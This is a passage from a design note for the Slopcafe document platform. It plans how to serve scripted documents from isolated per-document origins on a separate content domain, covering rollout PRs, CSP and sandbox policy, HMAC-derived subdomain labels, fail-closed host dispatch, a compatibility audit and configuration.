   version stamp (e.g., `ammonia-scripted-v1.0` — keeping static `sanitize()`
   and static `sanitizer_version()` byte-identical so static re-pushes do not
   mint spurious versions), profile included in `updateDocumentCore`'s
   identical-write collapse key, **`script_profile` added to every envelope
   that returns `H`** (`read_document format:"html"`, `view_document`, version
   history, backup records, plus `X-Script-Profile` header on HTTP Bearer
   `/raw`, `/d/:id`, `/s/:slug`), `view_document` guardrail keeping
   script-bearing `H` out of `#doc-fallback` (landed **before** any scripted
   writes are reachable), advisories, per-version backup/restore preservation,
   contract/OpenAPI, and audit event. **No HTTP, MCP, or admin door can select
   the scripted profile until PR 4.**
   *Tests:* `cargo test` + `bypass_corpus.rs` (static unchanged, scripted
   allowlist enforced, `markdown.rs` drops `<script>`), `test/advisories.test.mjs`,
   `test/contract.test.mjs`, `test/backup-format.test.mjs`, `test/audit.test.mjs`,
   `test/openapi.test.mjs`, `test/mcp-errors.test.mjs` (`view_document`
   guardrail + `read_document format:"html"` `script_profile` echo), and no-op
   collapse test (profile change writes a new version; identical static re-push
   still collapses).
4. **PR 4 — Scripted render gate, CSP/sandbox activation, recovery levers &
   opt-in write doors**
   (*Pre-PR-4 gate:* audit the **Flutter mobile app's HTML renderer** — which
   claims `/d/*` and `/s/*` via App Links / Universal Links and fetches `H` via
   Bearer `/s/:slug` & `/d/:id` — before enabling scripted writes, §11.2.)
   (`src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
   `src/console.ts`, `src/mcp-tools/*`): rung-3 scripted `RAW_CSP` (explicit
   `script-src` without `'self'`, explicit `worker-src 'none'; child-src 'none';
   frame-src 'none'; object-src 'none'; manifest-src 'none'`, explicit
   `connect-src 'none'`, `webrtc 'block'` where supported, `img-src data:`,
   `font-src data:`, defense-in-depth HTTP CSP `sandbox allow-scripts
   allow-same-origin` on live scripted `/raw`, and opaque `sandbox
   allow-scripts` without `allow-same-origin` by default on `/d/:id/v/:n/raw`)
   + matching iframe `SANDBOX` derived from the **served version's** profile;
   optional defense-in-depth prelude freezing `Document.prototype.cookie` and
   `window.cookieStore` (accident prevention only, not adversarial containment);
   per-origin "Reset saved state" lever (`Clear-Site-Data: "storage"`); visible
   "Scripted document" marker in shell chrome (no "Open standalone" link —
   removed by decision); `Cross-Origin-Opener-Policy: same-origin` on app-origin
   HTML (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells);
   and operator-only opt-in write controls (standing requirement per open
   decision #3, pending a later round's discussion).
   *Tests:* `test/e2e/scripted-docs.sh` + local browser verification matrix
   (rung-3 refusal in single-domain mode; static versions unchanged and
   opaque-origin in multi-origin mode; scripted headers emitting explicit
   `worker-src`/`child-src`/`frame-src`/`object-src`/`manifest-src 'none'`,
   `Permissions-Policy`, `Origin-Agent-Cluster: ?1`, `Cross-Origin-Resource-Policy:
   same-origin`, `X-DNS-Prefetch-Control: off`, and defense-in-depth HTTP CSP
   `sandbox allow-scripts allow-same-origin` + matching iframe `sandbox`;
   top-level navigation to any scripted `/raw` — public or private — redirects
   `302` to `slopcafe.com/d/:id` and never renders standalone; scripted doc on
   `<docA>.slopcafe.tech` gets real origin
   `window.origin === "https://<docA>.slopcafe.tech"` and persists state in
   `localStorage` and `IndexedDB` across reloads and across a v1 → v2 update;
   scripted doc on `<docB>.slopcafe.tech` cannot read `<docA>`'s `localStorage`
   or `IndexedDB`; `/d/:id/v/:n` draft preview runs opaque by default and cannot
   mutate live storage; scripted doc cannot read `window.parent.document` or
   `window.frameElement` and cannot strip its sandbox; `document.domain = …`
   setter throws; `navigator.serviceWorker.register(...)` and
   `new Worker(URL.createObjectURL(new Blob(...)))` both fail; a `srcdoc` iframe
   created by script inherits sandbox and CSP; **framed self-navigation
   (`location = "https://example.com/"`) is blocked by the shell's exact
   `frame-src`**; **the shell (`src/serve-shell.ts` / `SHELL_SCRIPT`) has no
   `message` event listener** (pinned regression test); **shell attribute vs.
   HTTP header profile mismatch fails safe to static**; `window.open` popups,
   modals, form submissions, and `fetch` are all blocked; mixed-profile
   `published_ver` vs `current_ver` and `/v/:n` rendering; shell "Scripted
   document" badge; COOP on app-origin HTML; `view_document` safe degradation
   and `read_document format:"html"` `script_profile` echo), plus **staging-only
   verification on real `slopcafe.com` + `*.slopcafe.tech`** (because
   `localhost` is a public suffix where `Domain=localhost` tests pass vacuously,
   §12): wildcard DNS (`AAAA * 100::` Proxied), proxied apex (`AAAA @ 100::`)
   + Workers Routes (`*.slopcafe.tech/*` and `slopcafe.tech/*`), WAF
   host-shape/method/path rule & rate limit, Universal SSL cert, Always Use
   HTTPS (`http://slopcafe.tech` → `https://slopcafe.tech` same-host first),
   HSTS (`max-age=31536000; includeSubDomains; preload`) on apex +
   `hstspreload.org` eligibility check, new-zone defaults off (Email Address
   Obfuscation, Rocket Loader, Web Analytics RUM, Bot Fight Mode; never
   Cloudflare Access), **real parent-domain cookie isolation + cookie-bombing
   test** (verifying `Domain=slopcafe.tech` never reaches `slopcafe.com`,
   opportunistic `Clear-Site-Data: "cookies"` clears sub-128 KB cookies without
   wiping `localStorage`, recording actual edge error status above 128 KB, and
   verifying manual `slopcafe.tech` cookie clearing recovers without logging out
   `slopcafe.com`), Chrome 3P-cookie-blocked / Incognito `SecurityError`
   handling, and Safari framed ephemeral storage behavior.
5. **PR 5 — Docs, runbooks & status flip** (`docs/security-model.md`,
   `docs/http-api.md` — updating `/raw` notes for multi-origin framed-only vs.
   Bearer REST on `slopcafe.com` — `docs/cloudflare-setup.md`,
   `docs/agent-setup-runbook.md`, `docs/feature-roadmap.md`,
   `skills/publishing.md`, SOLO spec §0/§5/§7, `CLAUDE.md`, `README.md`, this
   note, `npm run build:docs`).
   *Tests:* `npm run typecheck && npm test` (`test:docs-bundle`, `test:openapi`,
   `test:lockstep`) and `npm run test:e2e`.

---

## 1. Problem & goal

Documents render today under `<iframe sandbox="allow-popups
allow-popups-to-escape-sandbox">` (`SANDBOX` in `src/serve-policy.ts`) with
**no** `allow-scripts` and **no** `allow-same-origin`, behind a strict CSP
(`RAW_CSP` in `src/serve-policy.ts`). That static tier is safe *same-origin*
only because there is no script: the sandbox gives the frame an opaque origin,
so even though the bytes come from `slopcafe.com`, there is no script to reach
`slopcafe.com`'s cookies, session, or DOM.

The moment we want **scripted documents** (issue #3, "Consider supporting
JavaScript"), two requirements collide if we stop at a single shared content
domain:

1. **Isolation from the app origin (`slopcafe.com`):** A doc with
   `allow-scripts` served from `slopcafe.com` could script the app origin if the
   sandbox were ever misconfigured or navigated directly at `/d/:id/raw` —
   reading the operator session cookie surface, calling same-origin admin
   endpoints, or scraping CSRF nonces from `/admin/console/*`. Moving content to
   a separate registrable domain (`slopcafe.tech`) puts a hard cross-site
   boundary between documents and `slopcafe.com`.
2. **Per-document client-side state (`localStorage` / `IndexedDB`):** Useful
   scripted tools — for example, a game damage calculator saving a user's gear
   loadout, a checklist, or a personal scratchpad — need to save a small amount
   of state in `localStorage` or `IndexedDB` and get it back on the next visit.
   On a *shared* flat origin (`https://slopcafe.tech`), granting
   `allow-same-origin` would put *every* document in one shared storage jar and
   one shared DOM origin; omitting `allow-same-origin` forces an opaque origin
   (`null`) where `localStorage` and `IndexedDB` throw `SecurityError` and
   cannot persist anything at all.

The fix that satisfies both requirements cleanly is **per-document origins on a
separate registrable content domain**: serve every document from its own stable
origin, **`https://<docid>.slopcafe.tech`**, derived deterministically from its
unguessable 128-bit `public_id`. Each scripted document then runs with
`sandbox="allow-scripts allow-same-origin"` (no popups in v1):

- **Isolated from `slopcafe.com`:** distinct registrable domain (`.tech` ≠
  `.com`), zero app cookies, zero app DOM access, and cannot touch
  `window.parent` / `window.frameElement` to strip its own sandbox.
- **Isolated from every other document:** `<docA>.slopcafe.tech` and
  `<docB>.slopcafe.tech` are distinct origins, so each document gets its own
  private `localStorage` and `IndexedDB` jar.
- **No outbound API calls:** under `default-src 'none'` / `connect-src 'none'` /
  `webrtc 'block'` where supported, scripts cannot `fetch`/XHR/`WebSocket` out
  (with residual channels documented in §14).

**Goal:** make stateful scripted documents possible *without* forcing them
public, *without* breaking single-domain deployments, *without* weakening the
publication boundary (issue #43) or MCP Apps safety, and *without* moving the
load-bearing CSP/sanitize wall (plane 2 in §2) somewhere a deployer can replace
it.

## 2. Scope — which plane moves (and which must not)

From issue #26's taxonomy, the codebase has three planes. This feature touches
exactly one of them, and the discipline is in **not** touching the others:

- **Plane 1 — control/data plane** (`/mcp`, `/admin/*` JSON, write/read/search/
  pack APIs, `/openapi.json`, `/healthz`, `/.well-known/*`). Stays wholly on the
  app origin (`slopcafe.com`). Untouched.
- **Plane 2 — render wall** (`/raw` bytes + CSP + sanitize). *Its browser-framed
  bytes* relocate to per-document content origins (`<docid>.slopcafe.tech`). It
  stays **authoritative and non-optional** — this is not "frontend a deployer
  can swap," it is security infrastructure that now lives on per-document
  subdomains of a second registrable domain. The *shells* (the outer chrome at
  `/`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) stay on the app origin and point
  *at* the document's own `<docid>.slopcafe.tech` origin. Bundled platform
  documentation (`/docs`, `/docs/:name`, `/docs/:name/raw` in
  `src/platform-docs.ts`) is build-time static Markdown with no user scripting
  and stays on the app origin.
- **Plane 3 / plane-4 chrome** (consent `/authorize`, `/login`, `/logout`,
  `/admin/console/*`, `/d/:id/manage`, `/shell.js`, homepage branding). Stays on
  the app origin. Untouched.

The single most important non-goal: **the content origins must never become a
swappable/forkable surface.** They are served by the same authoritative Worker
code, reached via `*.slopcafe.tech/*`. Issue #26's "let people roll a custom
frontend" applies to plane 4 only — never to plane 2's byte path.

## 3. Decisions (locked for when this ships)

1. **One Worker, app Custom Domain + wildcard & apex content Workers Routes** —
   not two Workers (§4, §12). Origin isolation comes from the *hostname the
   browser sees*, not from separate compute.
2. **Per-document origins (`<docid>.slopcafe.tech`) with keyed one-way HMAC
   labels are the plan of record.** Every document gets its own stable origin
   derived via `docOriginLabel(public_id, ORIGIN_LABEL_KEY)` (26-char lowercase
   RFC 4648 base32 HMAC-SHA256 truncated to 128 bits, `/^[a-z2-7]{26}$/`,
   §4.1), preventing `public_id` recovery from DNS resolver logs or cleartext
   TLS SNI. `ORIGIN_LABEL_KEY` is a dedicated permanent secret that **must
   never rotate**.
3. **`CONTENT_ORIGIN` is the master switch.** Unset → single-domain, static-only,
   byte-identical to today. Set (with valid `APP_ORIGIN` and `ORIGIN_LABEL_KEY`)
   → multi-origin (`<docid>.slopcafe.tech`), JS-eligible (§5).
4. **ALL browser-rendered documents open ONLY inside the `slopcafe.com` viewer
   — no standalone mode.** `<docid>.slopcafe.tech` serves document bytes only
   as a frame of `slopcafe.com` (`Sec-Fetch-Dest: iframe` plus `frame-ancestors
   https://slopcafe.com`). A top-level browser visit (`Sec-Fetch-Dest:
   document`) syntactically `302`-redirects to `https://slopcafe.com/d/:id` (or
   `/d/:id/v/:n`) with query strings stripped and before D1; anything else
   fails closed with opaque `404`. **"Open standalone" is removed entirely.**
   On `slopcafe.com`, uncredentialed and cookie-authenticated requests to
   `/d/:id/raw` and `/d/:id/v/:n/raw` return opaque `404` so a browser can
   never navigate directly to executable document HTML on the app origin.
   Programmatic **API and MCP reads** (`read_document`, `/text`, `/source`,
   `/links`, and `Authorization: Bearer` reads of `/d/:id`, `/s/:slug`,
   `/d/:id/raw`, `/d/:id/v/:n/raw` used by headless scripts and
   `CORS_ALLOWED_ORIGINS` web clients) stay on `slopcafe.com` and are
   unaffected — Bearer headers are never ambient in a browser navigation, and
   those responses keep non-executable headers (never relaxing `RAW_CSP` on
   `slopcafe.com`, and adding bare CSP `sandbox` — opaque origin, zero flags —
   plus `X-Script-Profile` on app-origin Bearer `/raw`, `/d/:id`, and `/s/:slug`
   byte responses, §11.2).
5. **Private docs and historical versions render on `<docid>.slopcafe.tech` via
   a short-lived capability token** minted by the app-origin shell after its
   authorization check passes (§6). This keeps "private + scripted" possible
   across the cookie boundary and preserves operator-only historical versions
   even for public documents.
6. **Scripted versions use `sandbox="allow-scripts allow-same-origin"` (still no
   popups in v1), enforced in BOTH the iframe attribute and defense-in-depth
   HTTP CSP `sandbox`.** The script profile lives per version on `versions`
   (like `source_format`), and sandbox + `RAW_CSP` are derived from the
   **served version's** profile (§8–§9). Static versions keep
   `sandbox="allow-popups allow-popups-to-escape-sandbox"` (opaque origin,
   scriptless) even on `<docid>.slopcafe.tech`.
7. **The token substitutes for the principal/visibility check only** — never for
   the host-to-path binding (`timingSafeEqual(hostLabel, docOriginLabel(pathId,
   ORIGIN_LABEL_KEY))`), the framed-only gate, the existence/revoked gate, or
   the publication boundary, all of which the content branch still enforces
   (§4, §6, §14). A leaked token cannot cross documents, cannot outlive a
   revoke, and a live-doc token cannot reach an unpromoted version.
8. **Cookie-free content domain & accepted cookie-bombing residual.** The
   platform never sets or reads cookies on `slopcafe.tech` (never Cloudflare
   Access). Domain-wide cookie bombing (>128 KB edge header limit; PSL is not a
   realistic fix for SOLO) is an accepted, documented residual risk, mitigated
   with automatic opportunistic `Clear-Site-Data: "cookies"` on sub-128 KB
   `Cookie`-bearing requests, manual `slopcafe.tech` cookie clearing as the
   guaranteed fallback, a staging cookie-bomb test, and an optional prelude
   freezing `Document.prototype.cookie` and `window.cookieStore` strictly as
   defense in depth (§11.1, §14).
9. **Proxied bare apex (`slopcafe.tech`) with HSTS preload.** Bare
   `slopcafe.tech` is proxied (`AAAA @ → 100::`, Workers Route
   `slopcafe.tech/*`), answers HTTPS with opaque `404` or `302` →
   `https://slopcafe.com` (never docs or APIs), redirects `http://slopcafe.tech`
   → `https://slopcafe.tech` on the same host first, sends `Strict-Transport-Security:
   max-age=31536000; includeSubDomains; preload`, and is submitted to
   **`hstspreload.org`** so sibling `<docid>.slopcafe.tech` origins are
   HTTPS-protected on first visit (§12).

## 4. Topology, DNS-safe `<docid>` encoding & host dispatch

### 4.1 Mapping `public_id` to a DNS-safe `<docid>` subdomain label

Slopcafe's `public_id` (`src/ids.ts`, `PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`) is
22 characters of **case-sensitive URL-safe base64** encoding 16 CSPRNG bytes
(128 bits). Raw `public_id` **cannot** be dropped verbatim into
`<public_id>.slopcafe.tech`:

- **DNS hostnames and browser `Origin` serialization are case-insensitive**
  (lowercased automatically), which collapses uppercase/lowercase base64url
  characters and breaks case-sensitive D1 lookups on `documents.public_id`.
- **Underscore (`_`) and leading/trailing hyphens (`-`) are illegal in RFC 1123
  hostname labels** and rejected by CA/Browser Forum wildcard TLS rules
  (`*.slopcafe.tech`) and browser URL stacks. Existing production documents
  already hold `public_id`s containing uppercase letters, `_`, and `-`.

To support every existing and future document with **zero D1 schema migration**
and **zero `public_id` leakage into DNS resolver logs or non-ECH TLS ClientHello
SNI** (where an unlisted public document's `public_id` *is* the entire read
capability, §14), `src/content-origin.ts` maps `public_id` to a **keyed one-way
HMAC label** (decided in Round 5):

```ts
docOriginLabel(publicId, labelKey) =
  base32Lower(HMAC-SHA256(labelKey, publicId).slice(0, 16))
```

- **Shape & validity:** 128 bits packed into **26 lowercase RFC 4648 base32
  characters** (strictly `/^[a-z2-7]{26}$/`, with 2 trailing zero pad bits; well
  under DNS's 63-char label limit: no uppercase, no `_`, no `-`, never `xn--`
  Punycode). 100% valid under RFC 1123 and Cloudflare's first-level wildcard
  Universal SSL (`*.slopcafe.tech`), and **stable for the lifetime of the
  document** across all versions.
- **Why no inversion is needed:** Both `/d/:id/raw` and `/d/:id/v/:n/raw`
  already carry `:id` in the path, so `contentHandler` never needs to invert the
  host label back to `public_id` — it computes `docOriginLabel(pathId,
  env.ORIGIN_LABEL_KEY)` forward and verifies `timingSafeEqual(hostLabel,
  expected)` **before touching D1**. (A stateless reversible base32 bijection
  was considered and rejected because anyone observing DNS or non-ECH SNI could
  invert `<docid>` straight back to `public_id`.)
- **Properties:** Zero `public_id` recovery from DNS/SNI logs; 128-bit collision
  resistance (~2^64 birthday bound); zero D1 schema migration.
- **Operational invariant (`ORIGIN_LABEL_KEY`, never rotated):**
  `ORIGIN_LABEL_KEY` must be a **dedicated permanent Wrangler secret** (distinct
  from `HMAC_PEPPER` and `OPERATOR_TOKEN` so rotating auth or capability-token
  secrets never shifts document origins) and **must never be rotated or lost**.
  Rotating or losing `ORIGIN_LABEL_KEY` changes every document's origin and
  orphans all saved `localStorage`/`IndexedDB` state. Back it up alongside
  disaster-recovery secrets.

Throughout this note, `<docid>.slopcafe.tech` is shorthand for
`<docOriginLabel(public_id, ORIGIN_LABEL_KEY)>.slopcafe.tech`.

### 4.2 Wrapper-stack placement & fail-closed host dispatch

`src/index.ts` exports a four-wrapper stack around `innerHandler`:

```ts
export default withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))));
```

Because `wrapWithOAuth` (`@cloudflare/workers-oauth-provider`) intercepts
`/mcp`, `/token`, `/register`, `/.well-known/oauth-authorization-server`, and
`/.well-known/oauth-protected-resource` **before** `innerHandler` runs — and
`withCors` answers `OPTIONS` preflights inside it — host dispatch **must** sit
**outside `wrapWithOAuth` and `withCors`** (e.g.,
`withContentOrigin(withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler)))))`),
with `withHeadSupport` wrapping the content branch so `HEAD /d/:id/raw` keeps
working.

In multi-origin mode (`CONTENT_ORIGIN` set), `withContentOrigin` normalizes
`new URL(req.url).host` (**lowercase-then-match**, with default port stripped;
rejecting trailing dots or malformed hosts) and dispatches **strictly**:

1. **Exact match on `APP_ORIGIN` host** (e.g., `slopcafe.com`) → app stack
   (`withAudit → wrapWithOAuth → withCors → withHeadSupport → innerHandler`).
2. **Strict `<docid>.<content-host>` match** (single lowercase label matching
   `/^[a-z2-7]{26}$/`, followed by `.${contentHost}` with matching port) →
   `withHeadSupport → contentHandler(req, env, ctx, hostLabel)`.
   - **Mandatory host-to-path binding:** On `GET/HEAD /d/:id/raw` and
     `GET/HEAD /d/:id/v/:n/raw`, `contentHandler` checks
     `timingSafeEqual(hostLabel, docOriginLabel(id, env.ORIGIN_LABEL_KEY))`
     **before touching D1** and returns opaque `404` on any mismatch. Document
     A's origin (`<docA>.slopcafe.tech`) can **never** serve Document B's bytes
     (`/d/<docB>/raw`), eliminating cross-document origin confusion
     structurally.
   - **Service-Worker & MIME-type defense-in-depth:** `contentHandler`
     immediately returns opaque `404` for any request carrying a
     `Service-Worker` request header, and content hosts **never** emit a
     JavaScript MIME type (`text/html; charset=utf-8` + `nosniff` only, §8).
   - **Uniform framed-only gate for ALL documents (decided in Round 5):**
     Checked **before touching D1** on `/d/:id/raw` and `/d/:id/v/:n/raw`
     (after host-to-path binding and `Service-Worker` rejection):
     - `Sec-Fetch-Dest === "iframe"` → proceed to D1/token/R2 and serve
       document bytes with `frame-ancestors https://slopcafe.com` (and
       defense-in-depth HTTP CSP `sandbox`, §8).
     - `Sec-Fetch-Dest === "document"` (a top-level browser visit) → syntactic
       `302` redirect to `${APP_ORIGIN}/d/${id}` (or
       `${APP_ORIGIN}/d/${id}/v/${n}`), **stripping any query string (`?t=`)**,
       with `Referrer-Policy: no-referrer` and `Cache-Control: no-store`.
       Because this runs purely syntactically before D1, it creates **zero
       existence oracle** (the `slopcafe.com` viewer enforces its own normal
       visibility/revocation/operator checks) and never forwards `?t=` onto the
       app-origin URL.
     - Anything else (absent `Sec-Fetch-Dest`, or any value other than
       `"iframe"` / `"document"`, such as `empty`, `object`, `embed`, `frame`,
       `image`, `script`, `worker`) → **fail closed with opaque `404`**.
   - **Opportunistic cookie self-healing:** Whenever a request reaching
     `contentHandler` carries a non-empty `Cookie` header (below Cloudflare's
     128 KB edge header limit), emit `Clear-Site-Data: "cookies"` on the
     response to clear stray `slopcafe.tech` cookies without touching
     `localStorage`/`IndexedDB` (§11.1).
3. **Bare `slopcafe.tech` apex (proxied for HSTS preload, decided in Round 5):**
   Over HTTPS (`https://slopcafe.tech/*`), return opaque `404` or an HTTPS
   `302` → `https://slopcafe.com` (never serving documents or APIs), carrying
   the zone's `Strict-Transport-Security: max-age=31536000; includeSubDomains;
   preload` header (paired with Cloudflare Always Use HTTPS redirecting
   `http://slopcafe.tech` → `https://slopcafe.tech` on the same host first,
   §12).
4. **Everything else → opaque `404` (fail closed):**
   Multi-level subdomains (`a.b.slopcafe.tech`), `www.slopcafe.tech`,
   wrong-length/invalid labels (`foo.slopcafe.tech`), `*.workers.dev`, preview
   URLs, stray CNAMEs, or trailing-dot hosts → opaque `404`.
   *(Note: these routes describe the Worker layer; Cloudflare's edge still
   serves its built-in `/cdn-cgi/*` endpoints on every proxied host outside the
   Worker — see §12.)*

```
   slopcafe.com            ────► ┌─ one Worker, one set of bindings ───────────────────┐
   (app origin, exact)           │  withContentOrigin (outermost, fail-closed)         │
                                 │    host === APP_ORIGIN host                         │
                                 │      → withAudit → wrapWithOAuth → withCors →       │
                                 │        withHeadSupport → innerHandler               │
                                 │        (planes 1, 3, 4 + plane-2 shells framing     │
                                 │         <docid>.slopcafe.tech + Bearer-only API)    │
                                 │                                                     │
   <docid>.slopcafe.tech   ────► │    host matches strict ^([a-z2-7]{26})\.slopcafe.tech$ │
   (per-document origin)         │      (lowercase-then-match → hostLabel)             │
                                 │      → withHeadSupport → contentHandler             │
                                 │        ONLY (Worker layer; CF owns /cdn-cgi/*):     │
                                 │          GET/HEAD /d/:id/raw      (label===hmac(id))│
                                 │          GET/HEAD /d/:id/v/:n/raw (label===hmac(id))│
                                 │            Sec-Fetch-Dest: iframe   → bytes + CSP   │
                                 │            Sec-Fetch-Dest: document → 302 viewer    │
                                 │            anything else / absent   → opaque 404    │
                                 │          GET /s/*, /docs, /docs/*,                  │
                                 │              /d/* (not ending in /raw) → 302 APP    │
                                 │        reject Service-Worker header (404),          │
                                 │        anonymous, no Set-Cookie, no OAuth/CORS,     │
                                 │        Clear-Site-Data: "cookies" if Cookie seen,   │
                                 │        explicit worker-src 'none' + CSP sandbox,    │
                                 │        opaque 404 for everything else               │
                                 │                                                     │
   bare slopcafe.tech      ────► │    apex (proxied for HSTS preload):                 │
   (HSTS preload apex)           │      HTTPS 404 or 302 → https://slopcafe.com        │
                                 │      (never docs or APIs; HSTS preload header)      │
                                 │                                                     │
   a.b.slopcafe.tech,      ────► │    anything else (*.workers.dev, preview URLs,      │
   other Host                    │      www, invalid/wrong-length labels)              │
                                 │      → opaque 404 (fail closed)                     │
                                 └─────────────────────────────────────────────────────┘
                                              │                    │
                                         D1 (META)             R2 (DOCS)
```

*(When `CONTENT_ORIGIN` is unset, `withContentOrigin` is a zero-cost pass-through
to the existing single-domain stack.)*

**Why syntactic redirects on `<docid>.slopcafe.tech` for `/s/*`, `/docs*`, and
non-`/raw` `/d/*`:** Sanitizer v1.6/v1.7 injects `target="_blank" rel="noopener
noreferrer"` on relative on-platform links (`href="/s/…"`, `href="/d/…"`,
`href="/docs…"`). When document bytes are served from
`https://<docid>.slopcafe.tech/d/:id/raw`, the browser resolves those relative
hrefs against `https://<docid>.slopcafe.tech`. Without routing them back to
`APP_ORIGIN`, every cross-document link in the corpus would 404 — including
links to `/d/<other>/v/<n>`, `/d/<other>/manage`, and `/d/<other>/text`. A
purely syntactic `302` redirect on `<docid>.slopcafe.tech` for `/s/<rest>`,
`/docs` / `/docs/<rest>`, and **any `/d/*` path not ending in `/raw` (or
`/raw/`)** → `${APP_ORIGIN}${pathname}${search}` touches no DB, creates no
existence oracle, preserves `Referrer-Policy: no-referrer`, and keeps stored R2
bytes completely origin-agnostic (preserving single-domain mode and backup
portability). Path validation must ensure the resolved `Location` target can
never leave `APP_ORIGIN` (rejecting leading `//`, backslashes `\`, or any URL
whose `.origin !== APP_ORIGIN` with opaque `404`). In-frame, the shell's exact
`frame-src https://<docid>.slopcafe.tech` blocks the `302` from loading
`slopcafe.com` inside the iframe, while clicked `target="_blank"` anchors on
static docs open normally in a new tab on `slopcafe.com`.

**Why one Worker, not two.** Serving a `/raw` requires a D1 lookup (resolve
`public_id` → `revoked_at` / `visibility` / `published_ver` / `current_ver` →
R2 key + `source_format` + per-version script profile) and an R2 GET. A "thin
proxy" content Worker would still need both bindings — it is not thin. A second
Worker buys *code* blast-radius isolation but **zero** extra *origin* isolation
— that is already won by `<docid>.slopcafe.tech`. Start with one Worker; revisit
only if the threat model later demands code isolation.

### 4.3 Compatibility audit: homepage (`/`), `/docs/*`, seeded docs & legacy `/raw` callers

Because ALL documents now render framed-only inside the `slopcafe.com` viewer
(with no standalone `/raw` mode), we audited every route in `src/index.ts`,
`src/serve-shell.ts`, `src/platform-docs.ts`, `src/seed-docs.ts`, and
`test/e2e/` that touches `/` (`HOMEPAGE_PUBLIC_ID`), project documentation, or
`/raw`:

| Surface | Current implementation on `main` | Depends on standalone / top-level `/raw`? | What would break & how the plan handles it |
|---|---|---|---|
| **Homepage (`GET /`, `HOMEPAGE_PUBLIC_ID`)** | `serveHomepage` (`src/serve-shell.ts`) renders a toolbar-less HTML shell on `slopcafe.com` with `<iframe sandbox="${SANDBOX}" src="/d/${homepageId}/raw">` under `SHELL_CSP` (never inline at top level; omits `noindex` so search engines index the shell's `<title>`/description/OG tags). | **No.** Already framed inside an `slopcafe.com` shell. | **Would break if omitted from PR 2:** leaving `serveHomepage` pointing at same-origin `/d/${homepageId}/raw` once app-origin `/raw` becomes Bearer-only would render a 404 iframe. **Handled in PR 2:** `serveHomepage` switches its iframe `src` to `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw` with exact `frame-src https://<homepageDocId>.slopcafe.tech`. The browser loads it with `Sec-Fetch-Dest: iframe` under `frame-ancestors https://slopcafe.com`, preserving `/` SEO unchanged. (A manual top-level visit to the iframe URL redirects `302` → `https://slopcafe.com/d/${homepageId}`.) |
| **Bundled platform docs (`GET /docs`, `/docs/:name`, `/docs/:name/raw`)** | `src/platform-docs.ts` (GitHub issue #4) replaced the old "docs mirrored as Slopcafe documents" (`doc-web.mjs`) workflow. All 22 docs in `scripts/platform-docs.json` compile at build time (`scripts/build-docs.mjs` → `src/generated/`) and serve statically on `slopcafe.com` (`/docs/:name` negotiates `Accept: text/markdown` or serves a `DOCS_SHELL_CSP` shell framing same-origin `/docs/:name/raw` under `DOCS_RAW_CSP`, shared-cached and CORS-eligible per `src/cors.ts`). | **No.** Never routes through `/d/:id/raw` or `*.slopcafe.tech`. | **Nothing breaks.** `/docs/*` stays entirely on `slopcafe.com` (build-time static Markdown, never user-scripted). Relative `href="/docs/…"` links inside static documents on `<docid>.slopcafe.tech` continue to open on `slopcafe.com` via syntactic `302` redirects (§4.2). |
| **Seeded corpus docs (`src/seed-docs.ts`, `slopcafe-docs-*`)** | Two entries in `scripts/platform-docs.json` (`slopcafe-docs-http-api-quickstart`, `slopcafe-docs-publishing-guide`) are auto-seeded into D1/R2 as public, promoted, static Markdown documents solely so MCP/agent tools (`read_document`, `search_documents`, `load_context_pack`) can read them. | **No.** Agents read via MCP or Bearer REST on `slopcafe.com`; humans opening `/s/slopcafe-docs-…` get the normal `slopcafe.com` viewer shell. | **Nothing breaks.** MCP and Bearer REST stay on `slopcafe.com`; `/s/slopcafe-docs-…` frames `<docid>.slopcafe.tech/d/:id/raw` via `Sec-Fetch-Dest: iframe`. |
| **Legacy pre-issue-#4 docs in D1/R2 (if any remain)** | Any older project documentation documents left over in D1/R2 from before issue #4 are ordinary static Slopcafe documents addressed via `/d/:id` or `/s/:slug`. | **No.** Viewer shells frame `/raw`; cross-doc links point at `/s/…`, `/d/…`, or `/docs/…`. | **Nothing breaks.** Their `/d/:id` and `/s/:slug` viewer shells frame `<docid>.slopcafe.tech/d/:id/raw`, and relative on-platform links redirect syntactically to `APP_ORIGIN` (§4.2). |
| **Uncredentialed non-iframe `curl`/HTTP fetches of `/d/:id/raw`** | Today (single-domain mode), anonymous `curl` can fetch `GET /d/:id/raw` directly without `Authorization` (used in `test/e2e/published-version.sh` lines 83/89/118 and mentioned in `docs/http-api.md`). | **Yes — this is the ONLY surface affected in multi-origin mode.** | **Would break in multi-origin mode:** app-origin `/d/:id/raw` is Bearer-only (anonymous `curl` → `404`), and content-origin `/d/:id/raw` requires `Sec-Fetch-Dest: iframe` (no header → `404`; browser top-level `document` → `302` to viewer). **Handled in PR 2 & PR 5:** single-domain mode (`CONTENT_ORIGIN` unset) stays byte-identical so existing single-domain E2E tests keep passing; in multi-origin mode, scripts/agents use Bearer REST or MCP on `slopcafe.com`, `test/e2e/content-domain.sh` exercises `Sec-Fetch-Dest` explicitly, and PR 5 updates `docs/http-api.md` (and `test/e2e/published-version.sh` if run against multi-origin). |

## 5. Configuration — the switch and the ladder

Four `[vars]` and one dedicated permanent secret, following the
`DEFAULT_DOCUMENT_VISIBILITY` / `SESSION_EPOCH` / `CORS_ALLOWED_ORIGINS` /
`HOMEPAGE_PUBLIC_ID` single-reader discipline (non-secret config in gitignored
`wrangler.toml`, documented in tracked `wrangler.toml.example`, declared in
`src/env.ts`, and read exclusively through normalizing helpers in
`src/content-origin.ts`):

```toml
[vars]
APP_ORIGIN             = "https://slopcafe.com"   # exact app origin for frame-ancestors & link redirects
CONTENT_ORIGIN         = "https://slopcafe.tech"  # UNSET = single-domain mode; SET = base origin for <docid>.<host>
ALLOW_DOCUMENT_SCRIPTS = "false"                  # JS opt-in; only honorable when CONTENT_ORIGIN is set
CAP_EPOCH              = "1"                      # rotation counter for content capability tokens (default "1")
```

Plus Wrangler secret (set via `wrangler secret put ORIGIN_LABEL_KEY`, required
whenever `CONTENT_ORIGIN` is set):

- **`ORIGIN_LABEL_KEY`** — dedicated permanent random secret (≥32 bytes of
  entropy, distinct from `HMAC_PEPPER` and `OPERATOR_TOKEN`) keying
